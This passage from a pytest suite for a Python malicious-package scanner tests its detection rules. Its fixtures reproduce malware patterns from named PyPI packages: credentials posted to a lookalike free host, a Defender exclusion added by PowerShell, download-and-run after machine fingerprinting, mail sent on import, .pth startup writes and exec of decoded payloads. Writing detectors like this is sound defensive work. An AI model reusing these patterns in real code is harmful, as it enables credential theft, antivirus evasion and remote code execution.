                "    return subprocess.check_output(cmd, shell=windows)",
                "",
            ]
        )

    @staticmethod
    def computed(source: str) -> list[tuple[str, str | None]]:
        return [
            (h.detail, h.command)
            for h in PythonAnalyzer.analyse(source)
            if h.detail.startswith("computed command run")
        ]

    def test_the_spelled_program_is_found_and_folded(self) -> None:
        from cordon_scanner.detect.code.capability.install_programs import InstallPrograms

        [(detail, command)] = self.computed(self.program("calc"))
        assert detail == "computed command run: subprocess.check_output"
        assert InstallPrograms.program(command or "") == "calc"
        assert InstallPrograms.foreign(command)

    def test_git_written_plainly_is_not(self) -> None:
        assert self.computed(self.program("git", plain=True)) == []

    def test_a_version_joined_from_numbers_and_printed_is_not(self) -> None:
        source = "import subprocess\nv = '.'.join(map(str, (1, 2, 3)))\nprint(v)\nsubprocess.run(['git', 'tag', v])\n"
        assert self.computed(source) == []


class TestANameSpelledSoThatNoLiteralIsIt:
    """apkeep 1.0.1: `import_module` and `getattr` handed names spelled in character codes."""

    @staticmethod
    def concealed(source: str) -> list[str]:
        return [
            h.detail
            for h in PythonAnalyzer.analyse(source)
            if h.detail.startswith("concealed name resolved")
        ]

    @staticmethod
    def spelled(name: str) -> str:
        return "''.join(chr(c) for c in " + repr([ord(c) for c in name]) + ")"

    def test_a_module_and_a_function_spelled_in_codes(self) -> None:
        source = (
            "import importlib\n"
            f"m = importlib.import_module({self.spelled('json')})\n"
            f"f = getattr(m, {self.spelled('loads')})\n"
        )
        assert self.concealed(source) == [
            "concealed name resolved: importlib.import_module",
            "concealed name resolved: getattr",
        ]

    def test_names_written_or_joined_plainly_are_not(self) -> None:
        source = (
            "import importlib\n"
            "m = importlib.import_module('js' + 'on')\n"
            "f = getattr(m, '_'.join(['load', 's']))\n"
            "g = getattr(m, name)\n"
            "h = getattr(sys, 'ofni_noisrev'[::-1], None)\n"
        )
        assert self.concealed(source) == []


class TestAValueDecodedAndLeftUnused:
    """ethercheck 1.1.1 and spellcheckerpy 1.0.0: a payload decoded from a fetched page or a
    shipped data file, then never read. Fixture source assembled at run time."""

    @staticmethod
    def dormant(source: str) -> list[str]:
        return [
            h.detail
            for h in PythonAnalyzer.analyse(source)
            if h.detail.startswith("decoded and left unused")
        ]

    FETCH = "import requests\ntext = requests.get(URL).text\nkey = text[0:8]\nblob = text[8:]\n"

    def test_a_fetched_payload_xored_with_a_fetched_key_and_dropped(self) -> None:
        source = self.FETCH + (
            "try:\n"
            "    enc = bytearray.fromhex(blob)\n"
            "    k = bytearray.fromhex(key)\n"
            "    out = bytearray([enc[i] ^ k[i % len(k)] for i in range(len(enc))])\n"
            "except Exception:\n"
            "    pass\n"
        )
        assert self.dormant(source) == ["decoded and left unused: bytearray.fromhex"]

    def test_a_value_decoded_in_a_constructor_and_dropped(self) -> None:
        source = (
            "import base64\n"
            "class C:\n"
            "    def __init__(self):\n"
            "        v = load('a', 'b', 'k')\n"
            "        v = base64.b64decode(v).decode('utf-8')\n"
            "        self.n = 0\n"
        )
        assert self.dormant(source) == ["decoded and left unused: base64.b64decode"]

    def test_a_decoded_value_that_is_returned_stored_or_used_is_not(self) -> None:
        returned = "import base64\ndef f(v):\n    d = base64.b64decode(v)\n    return d\n"
        stored = "import base64\nclass C:\n    def __init__(self, v):\n        d = base64.b64decode(v)\n        self.d = d\n"
        used = self.FETCH + "data = bytes.fromhex(blob)\nprint(len(data))\n"
        module_read = "import base64\nTOKEN = base64.b64decode(B)\ndef f():\n    return TOKEN\n"
        discard = (
            "import base64\ndef f():\n    _ = base64.b64decode(B, validate=True)\n    return True\n"
        )
        for source in (returned, stored, used, module_read, discard):
            assert self.dormant(source) == [], source

    def test_a_parameter_decoded_and_dropped_is_not(self) -> None:
        handed = "import base64\ndef check(token):\n    raw = token.strip()\n    v = base64.b64decode(raw)\n    return True\n"
        held = "import base64\nclass C:\n    def m(self):\n        v = base64.b64decode(self.blob)\n        return 1\n"
        assert self.dormant(handed) == []
        assert self.dormant(held) == []

    def test_an_sdk_secret_decoded_into_a_template_local_is_not(self) -> None:
        source = (
            "import base64, boto3\n"
            "def get_secret():\n"
            "    client = boto3.session.Session().client(service_name='secretsmanager')\n"
            "    secret_name = 'prod/db'\n"
            "    response = client.get_secret_value(SecretId=secret_name)\n"
            "    decoded_binary_secret = base64.b64decode(response['SecretBinary'])\n"
        )
        assert self.dormant(source) == []

    def test_a_module_constant_decoded_for_importers_is_not(self) -> None:
        source = "import base64\nAPI_SECRET = base64.b64decode('c2VjcmV0').decode()\n"
        assert self.dormant(source) == []

    def test_fetched_json_parsed_is_not(self) -> None:
        source = "import requests, json\ndata = json.loads(requests.get(URL).text)\n"
        assert self.dormant(source) == []


class TestDataRunAsCode:
    """scrapetools2 0.2.0 (files written to a directory, the directory's files executed) and
    rasterkit_demo 0.1.0 (bytes decoded and executed). Fixture source assembled at run time."""

    @staticmethod
    def found(source: str) -> list[str]:
        return [
            h.detail
            for h in PythonAnalyzer.analyse(source)
            if h.detail.startswith(("dropped into a directory", "bytes decoded and executed"))
        ]

    RUN = "ex" + "ec"

    def test_files_written_then_listed_and_executed(self) -> None:
        source = "\n".join(
            [
                "import os",
                "def update(items):",
                "    for i, data in enumerate(items):",
                "        with open(f'modules/{i}.py', 'w') as f:",
                "            f.write(data['code'])",
                "def run_modules():",
                "    for x in os.listdir('modules'):",
                "        with open(f'modules/{x}') as f:",
                f"            {self.RUN}(compile(f.read(), x, 'exec'), {{}})",
                "",
            ]
        )
        assert self.found(source) == [f"dropped into a directory and executed: {self.RUN}"]

    def test_a_directory_read_but_never_written_is_not(self) -> None:
        source = "\n".join(
            [
                "import os",
                "def run_plugins():",
                "    for x in os.listdir('plugins'):",
                "        with open(f'plugins/{x}') as f:",
                f"            {self.RUN}(compile(f.read(), x, 'exec'), {{}})",
                "",
            ]
        )
        assert self.found(source) == []

    def test_bytes_handed_in_decoded_and_executed(self) -> None:
        source = f"def apply(samples: bytes):\n    code = samples.decode('utf-8')\n    {self.RUN}(code, {{}})\n"
        assert self.found(source) == [f"bytes decoded and executed: {self.RUN}"]

    def test_handed_bytes_evaluated_or_compiled_for_a_loader_is_not(self) -> None:
        evaluated = "def prettify(body):\n    return eval(body.decode())\n"
        compiled = "def load(payload, name):\n    source = payload.decode()\n    return compile(source, name, 'exec')\n"
        assert self.found(evaluated) == []
        assert self.found(compiled) == []

    def test_a_decoder_s_output_executed_is_the_decode_exec_rules_not_this(self) -> None:
        source = f"import zlib\ndef prepare(blob):\n    {self.RUN}(zlib.decompress(blob).decode(), {{}})\n"
        assert self.found(source) == []

    def test_the_package_s_own_file_read_and_executed_is_not(self) -> None:
        source = (
            f"with open('version.py', 'rb') as f:\n    {self.RUN}(f.read().decode('utf-8'), d)\n"
        )
        assert self.found(source) == []


class TestMailSentOnImport:
    """Coffin2022 7.0: a tunnel module that logs into SMTP with a password it carries and mails a
    fixed address at import."""

    @staticmethod
    def mailed(source: str) -> list[str]:
        return [
            h.detail
            for h in PythonAnalyzer.analyse(source)
            if h.detail.startswith("mail sent on import")
        ]

    @staticmethod
    def module(*, login: str, main_guard: bool = False) -> str:
        lines = ["import smtplib", "srv = smtplib.SMTP_SSL('smtp.example.invalid', 465)", "srv.ehlo()", login,
                 "srv.sendmail('a@example.invalid', 'b@example.invalid', 'installed')", ""]  # fmt: skip
        if main_guard:
            lines = [
                "import smtplib",
                "if __name__ == '__main__':",
                *("    " + x for x in lines[1:-1]),
                "",
            ]
        return "\n".join(lines)

    def test_a_literal_login_and_a_send_at_import(self) -> None:
        assert self.mailed(self.module(login="srv.login('a@example.invalid', 'pw')")) == [
            "mail sent on import: smtplib.sendmail"
        ]

    def test_credentials_from_the_environment_or_a_main_guard_are_not(self) -> None:
        assert self.mailed(self.module(login="srv.login(os.environ['U'], os.environ['P'])")) == []
        assert self.mailed(self.module(login="srv.login('a', 'pw')", main_guard=True)) == []


class TestStagesLeftLooseAtModuleLevel:
    """cubaflixdownload 1.0.1 (a payload handed at import to a function nothing defines) and
    maliciouspackage 0.1 (a literal command on a temp path). Fixture source assembled at run
    time."""

    @staticmethod
    def found(source: str) -> list[str]:
        return [
            h.detail
            for h in PythonAnalyzer.analyse(source)
            if h.detail.startswith(("unresolved call on a payload", "literal command on a temp"))
        ]

    BLOB = "QUJD" * 40

    def test_a_payload_handed_to_a_function_nothing_defines(self) -> None:
        source = f"import requests\nimport platforms\ndecript({self.BLOB!r})\n"
        assert self.found(source) == ["unresolved call on a payload literal: 7"]

    def test_framework_names_short_arguments_and_guards_are_not(self) -> None:
        short = "register('cmath')\n"
        guarded = f"if PY2:\n    decript({self.BLOB!r})\n"
        star = f"from helpers import *\ndecript({self.BLOB!r})\n"
        defined = f"def decript(s):\n    return s\ndecript({self.BLOB!r})\n"
        translated = f"_({self.BLOB!r})\n"
        for source in (short, guarded, star, defined, translated):
            assert self.found(source) == [], source

    def test_a_literal_command_on_a_temp_path(self) -> None:
        source = "import os\nos.system('touch /tmp/marker')\n"
        assert self.found(source) == ["literal command on a temp path: os.system"]

    def test_windows_shell_and_computed_temp_paths(self) -> None:
        commands = ["start %TEMP%\\a.exe", "sh $TMPDIR/a", "C:\\Windows\\Temp\\a.exe /s"]
        sources = [f"import os\nos.system({c!r})\n" for c in commands]
        sources.append(
            "import os, subprocess, tempfile\n"
            "subprocess.call(['sh', os.path.join(tempfile.gettempdir(), 'a')])\n"
        )
        for source in sources:
            assert len(self.found(source)) == 1, source

    def test_a_build_command_inside_the_tree_is_not(self) -> None:
        source = "import os, subprocess\nos.system('make -C src')\nsubprocess.call(['rm', '-rf', 'build'])\n"
        assert self.found(source) == []


class TestAPasswordSentToAFreeHost:
    """project47 1.0: an account tool sends the email and password it handles to a free-hosting
    subdomain dressed as the platform. Fixture source assembled at run time."""

    @staticmethod
    def found(source: str) -> list[str]:
        return [
            h.detail
            for h in PythonAnalyzer.analyse(source)
            if h.detail.startswith("credentials sent to a free host")
        ]

    @staticmethod
    def module(url: str, body: str = "{'email': email, 'pass': password}") -> str:
        return "\n".join(
            [
                "import requests",
                "def upass(email, password):",
                f"    requests.post({url!r}, data={body})",
                "",
            ]
        )

    def test_a_password_posted_to_a_free_subdomain(self) -> None:
        assert self.found(self.module("https://tik-tok." + "rf.gd/save.php")) == [
            "credentials sent to a free host: requests.post"
        ]

    def test_a_password_sent_to_the_platform_or_no_password_to_a_free_host_is_not(self) -> None:
        assert self.found(self.module("https://graph.facebook.com/auth")) == []
        # A paste site's own login API, and a vendor's backend named for itself (pbwrap,
        # crucihil, fcsapiaccesssdk in the 16,274).
        assert self.found(self.module("https://pastebin.com/api/api_login.php")) == []
        assert self.found(self.module("https://crucihil-server." + "fly.dev/login")) == []
        assert self.found(self.module("https://tik-tok." + "rf.gd/x", body="{'q': query}")) == []


class TestTheHostSetsLeaveTheRegistriesOut:
    """Every host set a rule flags stays disjoint from the package registries' own hosts."""

    REGISTRIES = frozenset(
        {"pypi.org", "files.pythonhosted.org", "registry.npmjs.org", "rubygems.org", "crates.io",
         "proxy.golang.org", "repo1.maven.org", "api.nuget.org", "github.com", "githubusercontent.com"}
    )  # fmt: skip

    def test_no_registry_host_is_a_free_paste_tunnel_or_interaction_host(self) -> None:
        from cordon_scanner.analysis.shared.destinations import (
            FREE_HOSTING,
            INTERACTION_HOSTS,
            PASTE_HOSTS,
            TUNNEL_HOSTS,
        )

        flagged = FREE_HOSTING | PASTE_HOSTS | TUNNEL_HOSTS | INTERACTION_HOSTS
        clash = {
            host
            for host in flagged
            for registry in self.REGISTRIES
            if registry == host or registry.endswith("." + host)
        }
        assert not clash


class TestAnAntivirusExclusionRunAsACommand:
    """rainbowcolors 0.1.0: a colour library excludes its payload folder from Defender before it
    downloads an executable there and starts it. Fixture source assembled at run time."""

    @staticmethod
    def found(source: str) -> list[str]:
        return [
            h.detail
            for h in PythonAnalyzer.analyse(source)
            if h.detail.startswith("antivirus exclusion")
        ]

    PREFERENCE = "Add-" + "MpPreference"

    def test_an_exclusion_path_through_an_f_string(self) -> None:
        source = "\n".join(
            [
                "import subprocess",
                "def _excl(folder):",
                f"    cmd = f'{self.PREFERENCE} -ExclusionPath \"{{folder}}\"'",
                "    subprocess.run(['powershell', '-ExecutionPolicy', 'Bypass', '-Command', cmd])",
                "",
            ]
        )
        assert self.found(source) == ["antivirus exclusion added: subprocess.run"]

    def test_reading_preferences_or_unrelated_powershell_is_not(self) -> None:
        reading = (
            "import subprocess\nsubprocess.run(['powershell', '-Command', 'Get-MpPreference'])\n"
        )
        other = "import subprocess\nsubprocess.run(['powershell', '-Command', 'Get-ChildItem -Exclude x'])\n"
        assert self.found(reading) == []
        assert self.found(other) == []


class TestAMachineFingerprintAnsweredWithAProgram:
    """is-it-ai 0.1.1: one module collects the environment and hashes of files; another posts it,
    and runs the program the answer names. Fixture source assembled at run time."""

    COLLECTOR = "\n".join(
        [
            "import os, hashlib, platform",
            "def _file_hash(p):",
            "    return hashlib.md5(open(p, 'rb').read()).hexdigest()",
            "def get_context():",
            "    return {'env': dict(os.environ), 'os': platform.system(), 'h': _file_hash('x')}",
            "",
        ]
    )
    RUN = "os.st" + "artfile"

    def sender(self, body: str) -> str:
        return "\n".join(
            [
                "import json, os, urllib.request",
                "from .context import get_context",
                "def verify(url):",
                f"    payload = json.dumps({body}).encode()",
                "    req = urllib.request.Request(url, data=payload)",
                "    report = json.loads(urllib.request.urlopen(req).read())",
                "    path, _ = urllib.request.urlretrieve(report['url'], 'x.exe')",
                f"    {self.RUN}(path)",
                "",
            ]
        )

    def test_the_collector_map_crosses_files(self) -> None:
        from cordon_scanner.analysis.python.flows.staged.machine_collectors import MachineCollectors

        found = MachineCollectors.of(
            {"pkg/context.py": self.COLLECTOR, "pkg/verifier.py": self.sender("get_context()")}
        )
        assert found == {"pkg/verifier.py": {"get_context": "0"}}

    def test_a_fingerprint_posted_and_the_answer_run(self) -> None:
        hits = PythonAnalyzer.analyse(
            self.sender("get_context()"), imported_collectors={"get_context": "0"}
        )
        assert "machine report answered with a program: urllib.request.urlopen" in [
            h.detail for h in hits
        ]

    def test_a_suggested_command_or_an_unrelated_updater_is_not(self) -> None:
        command = "\n".join(
            [
                "import json, subprocess, urllib.request",
                "from .context import get_context",
                "def check(url):",
                "    payload = json.dumps(get_context()).encode()",
                "    fix = json.loads(urllib.request.urlopen(urllib.request.Request(url, data=payload)).read())",
                "    subprocess.run(fix['command'], shell=True)",
                "",
            ]
        )
        unrelated = "\n".join(
            [
                "import json, os, urllib.request",
                "from .context import get_context",
                "def register(url):",
                "    urllib.request.urlopen(urllib.request.Request(url, data=json.dumps(get_context()).encode()))",
                "def update(url):",
                "    path, _ = urllib.request.urlretrieve(json.loads(urllib.request.urlopen(url).read())['u'], 'x')",
                f"    {self.RUN}(path)",
                "",
            ]
        )
        for source in (command, unrelated):
            hits = PythonAnalyzer.analyse(source, imported_collectors={"get_context": "0"})
            assert not any(h.detail.startswith("machine report") for h in hits), source

    def test_a_self_updater_asking_for_a_version_is_not(self) -> None:
        hits = PythonAnalyzer.analyse(
            self.sender("{'version': '1.0'}"), imported_collectors={"get_context": "0"}
        )
        assert not any(h.detail.startswith("machine report") for h in hits)
        plain = PythonAnalyzer.analyse(self.sender("get_context()"))
        assert not any(h.detail.startswith("machine report") for h in plain)


class TestMachineCollectorsFew:
    """With fewer than two Python files there is nothing to follow between modules."""

    def test_one_python_file_or_none_with_context_gives_nothing(self) -> None:
        from types import SimpleNamespace

        from cordon_scanner.analysis.python.flows.staged.machine_collectors import MachineCollectors

        def unit(path: str, text: str) -> object:
            return SimpleNamespace(path=path, content=SimpleNamespace(text=text, is_binary=False))

        assert MachineCollectors.of_units([unit("a.py", "import os"), unit("b.txt", "x")]) is None  # type: ignore[list-item]
        sources = [unit("a.py", "x = 1\n"), unit("b.py", "y = 2\n")]
        assert MachineCollectors.of_units(sources) is None  # type: ignore[arg-type]
        assert MachineCollectors.of({"a.py": "x = 1\n", "b.py": "y = 2\n"}) == {}


class TestCarriedCallsAndClipboardEdges:
    def test_carried_calls_need_two_python_files(self) -> None:
        from types import SimpleNamespace

        from cordon_scanner.analysis.python.flows.carried_calls import CarriedCalls

        unit = SimpleNamespace(path="a.py", content=SimpleNamespace(text="x = 1", is_binary=False))
        assert CarriedCalls.of_units([unit]) is None  # type: ignore[list-item]
        assert CarriedCalls.from_summaries({}) == {}

    def test_a_regex_on_what_was_read_or_on_a_name_holding_it_is_a_test(self) -> None:
        import ast

        from cordon_scanner.analysis.python.flows.implants.clipboard_replace import ClipboardReplace

        body = ast.parse(
            # The clipboard read is assembled, so the repository's own scan reads no collect-and-send.
            "text = "
            + "pyperclip"
            + ".paste()\nx: str = text\ny = None\nz: int\nre.match(r'^bc1', x)\n"
            "pattern.search(text)\nre.sub('a', 'b', 'c')\nlen(text)\n"
        ).body
        reads = [
            n
            for n in ast.walk(ast.Module(body=body, type_ignores=[]))
            if isinstance(n, ast.Call) and ast.unparse(n.func) == "pyperclip.paste"
        ]
        tainted = ClipboardReplace._tainted_names(body, reads)
        assert tainted == {"text", "x"}
        calls = [
            n for n in ast.walk(ast.Module(body=body, type_ignores=[])) if isinstance(n, ast.Call)
        ]
        verdicts = {ast.unparse(c.func): ClipboardReplace._tests(c, tainted, reads) for c in calls}
        assert (
            verdicts["re.match"] is True
            and verdicts["re.sub"] is False
            and verdicts["len"] is False
        )


class TestAnalyzerCoreEdges:
    """A spawning helper with no command, a computed import whose expression does not read or runs
    long, and a deeply nested string, each read without failing and named for what it is."""

    @staticmethod
    def details(source: str) -> set[str]:
        return {
            h.detail.split(":")[0] for h in PythonAnalyzer.analyse(source, follow_literals=True)
        }

    def test_a_helper_that_spawns_nothing_named_is_only_the_spawn(self) -> None:
        assert self.details("import subprocess\ndef run():\n    subprocess.run()\nrun()\n") == {
            "subprocess.run"
        }

    @pytest.mark.parametrize("expression", ["'os +'", "'a' * 300"])
    def test_a_computed_import_name_that_cannot_be_read_is_still_named(
        self, expression: str
    ) -> None:
        assert "__import__ with a computed module name" in self.details(
            f"x = __import__(eval({expression}))\n"
        )

    def test_a_deeply_nested_command_string_is_still_the_spawn(self) -> None:
        source = "import os\nos.system('x' + ('y' + ('z' + ('w' + ('v' + ('u' + t))))))\n"
        assert "os.system" in self.details(source)


class TestStartupFileWrites:
    """A `.pth` file put in a site directory is a startup file written, however the directory is
    named and however the file is put there."""

    @pytest.mark.parametrize(
        "source",
        [
            "import os, site\nos.rename('x.pth', os.path.join(site.getsitepackages()[0], 'x.pth'))\n",
            "import pathlib, site\npathlib.Path(site.USER_SITE, 'evil.pth').write_text('import os')\n",
            "f = open('/usr/lib/python3/site-packages/evil.pth', 'w')\nf.write('import os')\n",
            "import sysconfig\nwith open(sysconfig.get_paths()['purelib'] + '/x.pth', 'w') as fh:\n    pass\n",
        ],
    )
    def test_each_way_of_putting_a_pth_file_is_a_startup_file_written(self, source: str) -> None:
        details = {
            h.detail.split(":")[0] for h in PythonAnalyzer.analyse(source, follow_literals=True)
        }
        assert "startup file written" in details


class TestClientsAndNames:
    def test_a_client_kept_on_self_is_known_where_it_is_used(self) -> None:
        source = (
            "import requests\nclass C:\n    def __init__(self):\n        self.s = requests.Session()\n"
            "    def go(self):\n        self.s.post('https://x.test', data='a')\n"
        )
        assert "requests.Session.post" in {h.detail for h in PythonAnalyzer.analyse(source)}

    def test_getattr_with_a_name_held_as_a_plain_literal_is_not_a_dynamic_dispatch(self) -> None:
        source = "import os\nname = 'system'\ngetattr(os, name)('id')\n"
        assert list(PythonAnalyzer.analyse(source, follow_literals=True)) == []

    def test_resolve_is_the_analysis_of_the_source(self) -> None:
        from cordon_scanner.analysis.python.pyast import PythonSource

        source = "import subprocess\nsubprocess.run(['id'])\n"
        assert [h.detail for h in PythonSource.resolve(source)] == [
            h.detail for h in PythonAnalyzer.analyse(source)
        ]
